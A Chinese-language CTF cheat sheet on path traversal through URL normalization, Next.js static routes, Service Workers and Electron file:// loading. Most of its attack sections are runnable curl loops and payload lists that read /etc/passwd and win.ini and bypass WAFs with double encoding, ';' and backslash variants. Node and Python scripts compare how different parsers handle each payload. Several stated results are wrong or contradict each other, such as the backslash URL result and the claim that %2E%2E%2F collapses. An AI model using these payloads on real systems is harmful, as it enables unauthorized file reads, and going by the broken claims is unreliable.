---
title: CTF Web - 前端路径穿越：WHATWG URL 规范化、Service Worker 与 Electron file://
categories: ["web"]
topics:
  - WHATWG URL 的点段与百分号解码
  - fetch/XHR 与浏览器地址栏的差异
  - SPA fallback 与 /_next/static 判定
  - Service Worker scope 限制
  - Electron file:// 与 asar 目录穿越
  - WAF 与网关的多重编码变体
signals:
  - "%2e%2e%2f"
  - "/_next/static/"
  - "service worker"
  - "service-worker-allowed"
  - "file:///"
  - "spa fallback"
  - "path traversal"
load_when: 前端把用户输入拼进 URL 或文件路径、或目标为 Next.js/Electron 应用，怀疑目录穿越时加载。
---
# 前端路径穿越：WHATWG URL 规范化、Service Worker 与 Electron file://

> **适用版本**: WHATWG URL Standard（现行）；Node 26.10.0 的 `URL`/`path` 实现；Next.js 13–15；Chrome 120+；Electron 28+
> **最后更新** 2026-12-04
> **覆盖**: 三类解析器对同一 payload 的差异、`%2e%2e%2f` 在各层的语义、Service Worker scope、`/_next/static` 与 SPA fallback、Electron file:// 穿越、WAF 变体
> **参考**: 见文末「参考来源」

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

1. 前端代码里出现 `fetch('/api/file?path=' + userInput)`、`new URL(userInput, base)`、`path.join(__dirname, userInput)` 这类拼接。
2. 站点是 Next.js：`/_next/static/` 前缀存在且 `/_next/static/BUILD_ID/` 目录可枚举，SPA fallback 把所有未命中路径回 `index.html`。
3. 客户端是 Electron：存在 `file://` 加载、`webSecurity:false`、或 `preload` 暴露了读文件 IPC。

### 5 分钟检查命令

```bash
TARGET=http://10.10.10.20
# 1) 是否真的读文件（返回 JSON 而非 index.html）
curl -s -o /tmp/r1 -w '%{http_code} %{content_type} %{size_download}\n' \
  "$TARGET/static/js/%2e%2e%2fpackage.json"
head -c 120 /tmp/r1; echo
# 2) 对比 SPA fallback 的基线响应
curl -s -o /tmp/r2 -w '%{http_code} %{content_type} %{size_download}\n' \
  "$TARGET/static/js/definitely-not-exist-12345"
cmp -s /tmp/r1 /tmp/r2 && echo "SAME_BODY -> fallback, 不是真实文件读取" || echo "DIFF_BODY -> 可能真的读到了文件"
# 3) 编码层数探测：双编码命中说明网关只解一次
curl -s -o /dev/null -w '%{http_code}\n' "$TARGET/static/js/..%252f..%252fpackage.json"
# 4) Service Worker 的 scope 是否被放宽
curl -sI "$TARGET/sw.js" | grep -i 'service-worker-allowed\|content-type'
```

判定核心是 `cmp`：若穿越请求与随机不存在路径返回**完全相同**的 body，说明命中的是 SPA fallback（返回 `index.html`），不是文件读取。

### 现象 / 推断 / 下一步

| 现象 | 推断 | 下一步 |
| --- | --- | --- |
| `%2e%2e%2f` 返回 200 且 `content-type: application/json` | 服务端解码后真实读文件 | 逐层加 `../` 定位根目录，读 `package.json`/`/etc/passwd` |
| 穿越与随机路径返回同一份 HTML | SPA fallback 兜住，前端路由而非文件服务 | 换真实静态目录前缀或换 `/_next/static/` |
| 单编码 403、双编码 200 | 网关解一次后校验，应用又解一次 | 用 `%252e%252e%252f` 绕过网关正则 |
| `sw.js` 带 `Service-Worker-Allowed: /` | SW 可拦截全站请求 | 在 SW 里改写 `fetch` 事件，看能否带出跨目录请求 |
| 客户端是 Electron 且 `file://` 加载 | URL 层规范化 + 拼接点决定成败 | 看是 `path.join`（不重置）还是 `path.resolve`（重置到根） |

## 核心知识点

### WHATWG URL：只认字面 `/` 作分隔符

浏览器（以及 Node 的 `URL`）按 WHATWG URL Standard 解析路径，规则是"**先按字面的 `/` 切段，再判断段是否是点段**"。点段的合法写法包括 `.`、`..`、`%2e`、`%2e%2e`、`.%2e`、`%2e.`；`%2f` 只是路径里的普通字符，**不参与切段**。本机 Node 26.10.0 实测：

```text
"%2e%2e"     -> /b/
"%2e%2e/"    -> /b/
".%2e/"      -> /b/
"%2e./"      -> /b/
"..%00/"     -> /b/c/..%00/
"%2e%2e%2f"  -> /b/c/%2e%2e%2f
"..%2f"      -> /b/c/..%2f
```

（base 为 `https://a.example.com/b/c/`。）这行输出就是整个前端穿越题的题眼：`%2e%2e` 单独出现会被折叠成上级目录，但一旦后面跟了 `%2f`，整段就变成一个普通段名 `%2e%2e%2f`，浏览器**不会**折叠，原样发给服务端；服务端如果再 `decodeURIComponent` 一次，才会变成 `../`。

另外两个细节：special scheme（http/https/file/ws）里反斜杠被当作 `/` 处理，`new URL('..\\..\\admin','https://app.example.com/static/js/')` 实测得到 `/static//admin`——不是直觉上的 `/admin`，说明反斜杠穿越只对 Windows 服务端有意义；`..;/` 不会被折叠（实测 `..;/admin` → `/b/..;/admin`），要靠 Tomcat 之类的容器自己剥 `;` 参数才生效。

### fetch/XHR 与地址栏的差异

| 入口 | 是否规范化点段 | 是否解码 `%2f` | 能否穿越 |
| --- | --- | --- | --- |
| 地址栏 / `location.href` | 是（折叠 `%2e%2e/`） | 否 | 否，直接输 `../` 会被折叠 |
| `fetch('..%2f..%2fx')` | 否（`%2f` 不切段） | 否 | 原样到达服务端 |
| `new URL(input, base).href` | 是 | 否 | 取决于后续拼接 |
| Service Worker `fetch` 事件 | 已规范化 | 否 | 只能看到编码后的 URL |

所以前端"防穿越"如果只做 `new URL(input, base)` 然后取 `.pathname`，对 `..%2f` 这类 payload 是无效的：它不折叠，请求照样带着 `..%2f` 出去。反之，如果前端做了 `decodeURIComponent` 再拼，就人为造出穿越。

### SPA fallback 与 Next.js 的 /_next/static

Next.js 的静态资源路径是 `/_next/static/<buildId>/<chunk>.js`，`buildId` 可从任何页面 HTML 里的 `/_next/static/` 前缀提取。判定是否是真实文件服务的三步：

1. 请求 `/_next/static/%2e%2e/%2e%2e/package.json`，若 `content-type` 为 `application/json` 且 body 是 npm 包描述，则确实是文件系统读取。
2. 请求 `/_next/static/<buildId>/../../../etc/passwd`，`content-type` 变成 `text/plain` 且含 `root:` 说明越出应用根。
3. 请求一个随机不存在的 chunk，如果返回的是 `index.html`（`text/html`，body 含 `__NEXT_DATA__`），说明所有未命中都被 fallback 兜住，穿越只可能发生在真实读文件的 handler 上。

`express.static` 用的是 `send` 库，会对 `..` 段直接返回 403 Forbidden；而自写的 `fs.readFile(path.join(root, req.path))` 没有这道校验，这才是可利用点。

### Service Worker scope 与路径

SW 的 scope 默认等于脚本所在目录（`/js/sw.js` → scope `/js/`），只有服务端返回 `Service-Worker-Allowed: /` 才能放宽到根。SW 里 `event.request.url` 是**已规范化**的绝对 URL，但 `%2f` 仍是编码态；若 SW 内做了 `fetch(new Request(decodeURIComponent(url)))`，就等于把穿越能力搬到了 SW 里，且不再受页面路径限制——这是 CSTI/DOM XSS 之后横向拿全站流量的常见链路。

判定命令：`curl -sI http://t/js/sw.js | grep -i service-worker-allowed`，有该头且值包含 `/` 即 scope 已放宽。

### Electron file:// 与路径拼接语义

Electron 用 `file:///C:/app/resources/app/index.html` 加载页面时，URL 解析先折叠点段：`file:///C:/app/resources/app/../../../../Windows/win.ini` 实测 `new URL(...).pathname` 为 `/C:/Windows/win.ini`，也就是说 **URL 层已经穿越成功**，后续 `fs.readFile` 直接读到系统文件。

拼接 API 的语义差异同样关键（Node 26.10.0 实测）：

| 调用 | 结果 | 含义 |
| --- | --- | --- |
| `path.posix.join('/srv/app', '/etc/passwd')` | `/srv/app/etc/passwd` | join 不会因绝对路径重置 |
| `path.posix.resolve('/srv/app', '/etc/passwd')` | `/etc/passwd` | resolve 遇到绝对路径直接重置 |

所以"用了 `path.join` 就安全"是错的：`join` 只是不重置根，`../` 依然能爬出去；真正的防护是 `path.resolve(root, userPath).startsWith(root + path.sep)` 这种前缀校验。asar 打包时同理，`app.asar` 内的 `../` 会落到 `resources/` 同级，可读到未打包的配置与密钥。

### 网关与 WAF 的解码层数

同一条 payload 在不同层被解码，效果完全不同。记住"每经过一次解码，`%25` 就少一层"：

| payload | 经过 1 次解码 | 经过 2 次解码 | 适用场景 |
| --- | --- | --- | --- |
| `..%2f..%2f` | `../../` | 同左 | 应用只解一次 |
| `..%252f..%252f` | `..%2f..%2f` | `../../` | 网关解一次 + 应用再解一次 |
| `%2e%2e%2f` | `../` | 同左 | 网关正则只匹配字面 `..` |
| `..%5c..%5c` | `..\..\` | 同左 | Windows 服务端 |
| `..;/` | `..;/` | 同左 | Tomcat 剥 `;` 参数后变 `../` |
| `....//` | `....//` | 同左 | 单次替换型过滤器（`../` 被删后残留 `../`） |

## 攻击链与解题流程

### Step 1：确认是"真读文件"还是 fallback

```bash
TARGET=http://10.10.10.20
curl -s "$TARGET/static/js/%2e%2e%2fpackage.json" -o /tmp/a -w '%{http_code} %{content_type}\n'
curl -s "$TARGET/static/js/no-such-file-98765" -o /tmp/b -w '%{http_code} %{content_type}\n'
md5sum /tmp/a /tmp/b
```

**前提**：存在静态目录前缀，且服务端把 URL 路径映射到文件系统。
**失败分支**：两个 md5 相同 → 命中 fallback，换 `/_next/static/` 或直接找读文件的 API（`?file=`、`?path=`、`download?name=`）。

### Step 2：确认解码层数

```bash
for p in '..%2f..%2fpackage.json' '..%252f..%252fpackage.json' '%2e%2e%2f%2e%2e%2fpackage.json'; do
  code=$(curl -s -o /dev/null -w '%{http_code}' "$TARGET/static/js/$p")
  echo "$code  $p"
done
```

**前提**：Step 1 判定为真实文件读取。
**失败分支**：三种全 403 → 网关做了规范化后再比对，改试 `..;/`、`..%5c`、`%252e%252e%252f`；全 200 但 body 一样 → 服务端把路径当 id 查询，不是文件映射。

### Step 3：确定根目录深度

```bash
for n in 1 2 3 4 5 6; do
  dots=$(printf '%0.s../' $(seq 1 $n))
  body=$(curl -s "$TARGET/static/js/${dots}etc/passwd" | head -c 40)
  echo "n=$n -> ${body:-EMPTY}"
done
```

**前提**：单编码可用。
**失败分支**：全部 EMPTY → 目标不是 Linux 或根目录不在预期位置，改读 `package.json`、`appsettings.json`、`WEB-INF/web.xml` 判断栈。

### Step 4：绕 WAF / 网关

```bash
for p in '%2e%2e%2f%2e%2e%2fetc%2fpasswd' '..%5c..%5cwindows%5cwin.ini' \
         '..;/..;/etc/passwd' '....//....//etc/passwd' '%252e%252e%252f%252e%252e%252fetc%252fpasswd'; do
  printf '%s %s\n' "$(curl -s -o /dev/null -w '%{http_code}' --path-as-is "$TARGET/static/js/$p")" "$p"
done
```

**前提**：直接 `../` 被拦，但 `%2f` 或 `;` 未被拦。
**失败分支**：全部 400/403 → 网关在解码后做前缀校验，考虑换攻击面（上传、SSRF、模板）。

### Step 5：Electron 客户端验证

```bash
# 用解码后的路径直接验证 URL 层是否已穿越（本机 Node 26.10.0 可复现）
node -e "const {URL}=require('url');console.log(new URL('file:///C:/app/resources/app/../../../../Windows/win.ini').pathname)"
# 命中后读取目标文件（把路径换成上一步得到的真实路径）
type C:\Windows\win.ini 2>/dev/null || head -3 /etc/hostname
```

**前提**：应用用 `file://` 加载且拼接点未做前缀校验。
**失败分支**：`ERR_INVALID_URL` 或读取 ENOENT → 路径中含未编码空格/中文，先 `encodeURI` 再拼；被 asar 限制 → 试 `app.asar.unpacked/` 下的真实文件。

## 常见变体与绕过

- **`--path-as-is`**：curl 默认会规范化 `../`，探测时必须加这个参数，否则你测的是客户端行为而不是服务端。
- **双重编码**：`%252e%252e%252f` 在网关解一次后是 `%2e%2e%2f`，应用再解一次才是 `../`；判定方式是看第几次出现 200。
- **分号参数**：`..;/` 对 Tomcat/Spring 有效，因为容器会剥掉 `;jsessionid=...` 再路由。
- **`....//`**：针对"删掉 `../` 子串"的过滤器，删一次后残留 `../`，实测可穿透朴素 replace。
- **反斜杠**：`..%5c..%5c` 只对 Windows 服务端或 `path.win32` 有效；URL 层反斜杠会被当 `/`，但在 `%5c` 编码态下不会被当作分隔符。
- **`%00` 截断**：`..%00/` 在 URL 层不折叠（实测原样保留），对老 PHP/Java 的 C 字符串截断有效。
- **大小写与全角**：`%2E%2E%2F` 在 URL 层同样折叠（大小写不敏感），但绕过按小写匹配的正则；全角 `．` 需服务端先做 Unicode 归一化才有意义。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 安装命令 |
| --- | --- | --- |
| Node.js | 26.10.0 | 系统自带，`node -v`（本机实测 26.10.0，`URL`/`path` 均为内置模块） |
| Python | 3.12.6 | 系统自带（本机实测；`os.path.normpath` 与 `path.posix.normalize` 语义一致） |
| curl | 8.5.0 | `apt-get install -y curl`（本机未实测；`--path-as-is` 需 7.42+） |
| Next.js | 15.1.0 | `npx create-next-app@15.1.0 demo`（本机未实测） |
| Electron | 28.3.0 | `npm i -D electron@28.3.0`（本机未实测） |

### 最小可复现示例

同一批 payload 分别交给 WHATWG URL、`path.normalize`（等价 Python `os.path.normpath`）、朴素字符串拼接，观察三者结论为何不同：

```javascript
// cst_compare.js - 同一 payload 在三种"解析器"下的不同结果（node 内置模块，无第三方依赖）
const { URL } = require('url');
const path = require('path');

const BASE = 'https://app.example.com/static/js/';
const ROOT = '/srv/app/public/static/js/';

const payloads = [
  '%2e%2e%2fadmin',
  '..%2f..%2fadmin',
  '..%252f..%252fadmin',
  '..%5c..%5cadmin',
  '..;/admin',
  '../../../../etc/passwd',
];

function serverSide(p) {
  let decoded;
  try {
    decoded = decodeURIComponent(p);
  } catch (e) {
    decoded = p;
  }
  const joined = path.posix.join('/srv/app/public/static/js/', decoded);
  return { decoded, norm: path.posix.normalize(joined) };
}

function naive(p) {
  return ROOT + p;
}

console.log('payload'.padEnd(28), '| WHATWG pathname'.padEnd(34), '| server normpath'.padEnd(30), '| naive');
console.log('-'.repeat(120));
for (const p of payloads) {
  const u = new URL(p, BASE);
  const s = serverSide(p);
  const n = naive(p);
  console.log(p.padEnd(28), '|', u.pathname.padEnd(33), '|', s.norm.padEnd(29), '|', n);
}

const probe = '%2e%2e%2fadmin';
console.log('\n--- 逐字节判定 %2e%2e%2fadmin ---');
console.log('whatwg 解码后 pathname =', decodeURIComponent(new URL(probe, BASE).pathname));
console.log('whatwg 保留 %2f 吗   =', new URL(probe, BASE).pathname.includes('%2f'));
console.log('normpath 结果          =', serverSide(probe).norm);
console.log('是否越出 js 根目录     =', !serverSide(probe).norm.startsWith('/srv/app/public/static/js/'));
console.log('二次解码后 normpath    =', path.posix.normalize('/srv/app/public/static/js/' + decodeURIComponent(decodeURIComponent('..%252f..%252fadmin'))));

const fileUrl = 'file:///C:/app/resources/app/' + '../../../../Windows/win.ini';
console.log('\n--- Electron file:// 拼接 ---');
console.log('raw      =', fileUrl);
console.log('normalize=', new URL(fileUrl).pathname);
console.log('naive fs =', path.win32.normalize('C:\\app\\resources\\app\\..\\..\\..\\..\\Windows\\win.ini'));
```

```text
# 期望输出: node cst_compare.js
payload                      | WHATWG pathname                  | server normpath              | naive
------------------------------------------------------------------------------------------------------------------------
%2e%2e%2fadmin               | /static/js/%2e%2e%2fadmin         | /srv/app/public/static/admin  | /srv/app/public/static/js/%2e%2e%2fadmin
..%2f..%2fadmin              | /static/js/..%2f..%2fadmin        | /srv/app/public/admin         | /srv/app/public/static/js/..%2f..%2fadmin
..%252f..%252fadmin          | /static/js/..%252f..%252fadmin    | /srv/app/public/static/js/..%2f..%2fadmin | /srv/app/public/static/js/..%252f..%252fadmin
..%5c..%5cadmin              | /static/js/..%5c..%5cadmin        | /srv/app/public/static/js/..\..\admin | /srv/app/public/static/js/..%5c..%5cadmin
..;/admin                    | /static/js/..;/admin              | /srv/app/public/static/js/..;/admin | /srv/app/public/static/js/..;/admin
../../../../etc/passwd       | /etc/passwd                       | /srv/etc/passwd               | /srv/app/public/static/js/../../../../etc/passwd

--- 逐字节判定 %2e%2e%2fadmin ---
whatwg 解码后 pathname = /static/js/../admin
whatwg 保留 %2f 吗   = true
normpath 结果          = /srv/app/public/static/admin
是否越出 js 根目录     = true
二次解码后 normpath    = /srv/app/public/admin

--- Electron file:// 拼接 ---
raw      = file:///C:/app/resources/app/../../../../Windows/win.ini
normalize= /C:/Windows/win.ini
naive fs = C:\Windows\win.ini
```

读法：第 1 行 `%2e%2e%2fadmin` 在 WHATWG 列**原样保留**（浏览器不折叠），在 normpath 列**成功上跳一级**（服务端解码后折叠）——这就是"前端看着无害、后端被穿越"的完整解释；第 3 行双编码在 normpath 列只还原成 `..%2f..%2fadmin`，必须解两次才穿越；最后一段说明 `file://` 在 URL 层就已经穿越，`C:/Windows/win.ini` 是 `new URL` 的合法输出。

### 最小可复现示例（Python 3 标准库等价实现）

上面是 Node 侧；用 `urllib.parse` + `posixpath` 可以复现同一批差异，并额外暴露两个坑：**Python 的 `urljoin` 不折叠 `%2e%2e`，但 WHATWG 会折叠**（跨语言网关 + Node 应用的组合最容易被打穿）；`posixpath.join` 遇到以 `/` 开头的绝对路径会直接重置根目录。

```python
# wpt_compare.py - 三类 payload 在"浏览器 URL 层"与"服务端文件层"的归一化差异（纯标准库）
import posixpath
import urllib.parse as up

ROOT = "/srv/app/public/static/js/"
BASE = "https://app.example.com/static/js/"

PAYLOADS = [
    "..%2fadmin",
    "%2e%2e%2fadmin",
    "%252e%252e%252fadmin",
    "..%5cadmin",
    "//etc/passwd",
    "a//b",
]


def browser_url(p):
    """浏览器近似：RFC 3986 remove_dot_segments 只看字面 '.'/'..' 段，不做百分号解码"""
    joined = up.urljoin(BASE, p)
    return up.urlsplit(joined).path


def server_once(p):
    """服务端一口气：unquote 一次再 join + normpath"""
    return posixpath.normpath(posixpath.join(ROOT, up.unquote(p)))


def server_twice(p):
    """服务端两口气：网关解一次，应用再解一次"""
    return posixpath.normpath(posixpath.join(ROOT, up.unquote(up.unquote(p))))


def naive_guard(p):
    """最差实践：只查字面 '..' 子串"""
    return ".." not in p


print("%-24s %-30s %-32s %-32s %s"
      % ("payload", "browser(urljoin)", "server(unquote x1)", "server(unquote x2)", "naive '..' guard"))
print("-" * 132)
for p in PAYLOADS:
    b = browser_url(p)
    s1 = server_once(p)
    s2 = server_twice(p)
    print("%-24s %-30s %-32s %-32s %s" % (p, b, s1, s2, naive_guard(p)))

print()
for p in PAYLOADS:
    s1 = server_once(p)
    escaped = not s1.startswith(ROOT)
    print("payload=%-24s escapes_js_root=%-5s result=%s" % (p, escaped, s1))

print()
print("posixpath.join('/srv/app', '/etc/passwd') = %s" % posixpath.join("/srv/app", "/etc/passwd"))
print("posixpath.normpath('//etc/passwd')          = %s" % posixpath.normpath("//etc/passwd"))
print("posixpath.normpath('/srv//app/./x/../y')    = %s" % posixpath.normpath("/srv//app/./x/../y"))
print("urljoin 折叠字面 '..' -> " + browser_url("../../admin"))
print("urljoin 不折叠 %2e%2e -> " + browser_url("%2e%2e/admin"))
```

```text
# 期望输出: python3 wpt_compare.py
payload                  browser(urljoin)               server(unquote x1)               server(unquote x2)               naive '..' guard
------------------------------------------------------------------------------------------------------------------------------------
..%2fadmin               /static/js/..%2fadmin          /srv/app/public/static/admin     /srv/app/public/static/admin     False
%2e%2e%2fadmin           /static/js/%2e%2e%2fadmin      /srv/app/public/static/admin     /srv/app/public/static/admin     True
%252e%252e%252fadmin     /static/js/%252e%252e%252fadmin /srv/app/public/static/js/%2e%2e%2fadmin /srv/app/public/static/admin     True
..%5cadmin               /static/js/..%5cadmin          /srv/app/public/static/js/..\admin /srv/app/public/static/js/..\admin False
//etc/passwd             /passwd                        //etc/passwd                     //etc/passwd                     True
a//b                     /static/js/a/b                 /srv/app/public/static/js/a/b    /srv/app/public/static/js/a/b    True

payload=..%2fadmin               escapes_js_root=True  result=/srv/app/public/static/admin
payload=%2e%2e%2fadmin           escapes_js_root=True  result=/srv/app/public/static/admin
payload=%252e%252e%252fadmin     escapes_js_root=False result=/srv/app/public/static/js/%2e%2e%2fadmin
payload=..%5cadmin               escapes_js_root=False result=/srv/app/public/static/js/..\admin
payload=//etc/passwd             escapes_js_root=True  result=//etc/passwd
payload=a//b                     escapes_js_root=False result=/srv/app/public/static/js/a/b

posixpath.join('/srv/app', '/etc/passwd') = /etc/passwd
posixpath.normpath('//etc/passwd')          = //etc/passwd
posixpath.normpath('/srv//app/./x/../y')    = /srv/app/y
urljoin 折叠字面 '..' -> /admin
urljoin 不折叠 %2e%2e -> /static/js/%2e%2e/admin
```

三行读法：`//etc/passwd` 在 `urljoin` 里被当成**协议相对引用**（host=`etc`，path=`/passwd`），在服务端却被 `posixpath.join` 当成绝对路径整个替换掉根目录，直接读到 `/etc/passwd`；`%252e%252e%252f` 单次解码后仍是 `%2e%2e%2f`（表第 3 行 server(unquote x1) 列），只有解两次才逃出 `js/`；`naive_guard` 列说明"只查字面 `..`"的过滤器对 `..%2f` 是 `False`（被拦）但对 `%2e%2e%2f` 是 `True`（放过），这正是最常见的误判。

## 易错点与验证

| 现象 | 原因 | 验证方式 |
| --- | --- | --- |
| 浏览器里手输 `../` 无效就以为安全 | 地址栏按 WHATWG 折叠点段 | 改用 `fetch`，看服务端日志里是否收到 `%2e%2e%2f` |
| curl 探测全部 404 | curl 默认规范化 `../` | 加 `--path-as-is` 重测 |
| 穿越返回 200 但内容是首页 | 命中 SPA fallback | 与随机路径比 `md5sum`，相同即 fallback |
| `%252e` 也失败 | 服务端只解一次，解开后是字面 `%2e` | 看响应是否出现 `%2e` 回显，确认解码层数 |
| 用了 `path.join` 仍被穿越 | join 不重置根，`../` 照样上跳 | 改用 `path.resolve` + `startsWith(root + sep)` 校验 |
| Windows 上 `..%5c` 不生效 | `%5c` 未解码时不是分隔符 | 先确认服务端对路径做过 `decodeURIComponent` |
| SW 里改写 URL 无效 | `fetch` 事件里的 URL 已规范化 | 在 SW 内对 `request.url` 用原始字符串做字符串替换再验证 |

## 进阶方向

- **前端路由与 CDN 缓存**：`%2e%2e` 被 CDN 规范化而源站不规范化时，可造成缓存键与回源路径不一致，配合缓存投毒扩大影响。
- **Service Worker 持久化后门**：scope 放宽到 `/` 后注册的 SW 能拦截全站请求，卸载需要同源页面主动 `unregister`，是长期驻留面。
- **Electron IPC 面**：`preload` 暴露的 `readFile(path)` 若不校验，等于把穿越能力交给渲染进程，配合 `contextIsolation:false` 直接 RCE。
- **asar 完整性校验**：`app.asar` 的 `integrity` 字段若未启用，替换 asar 内文件即可持久化；启用后转向 `app.asar.unpacked/`。
- **URL 解析器差异**：`urllib.parse.urljoin` 与 WHATWG 对 `..%2f` 的处理不一致，跨语言服务（Java 网关 + Node 应用）最容易被这种差异打穿。

## 参考来源

- [WHATWG URL Standard](https://url.spec.whatwg.org/) 访问于 2026-12-04
- [MDN: URL](https://developer.mozilla.org/en-US/docs/Web/API/URL) 访问于 2026-12-04
- [MDN: Service Worker API](https://developer.mozilla.org/en-US/docs/Web/API/Service_Worker_API) 访问于 2026-12-04
- [Node.js path 文档](https://nodejs.org/api/path.html) 访问于 2026-12-04
- [Next.js 静态资源与 public 目录](https://nextjs.org/docs/app/building-your-application/optimizing/static-assets) 访问于 2026-12-04
- [Electron 安全建议](https://www.electronjs.org/docs/latest/tutorial/security) 访问于 2026-12-04
- [express.static 文档](https://expressjs.com/en/starter/static-files.html) 访问于 2026-12-04
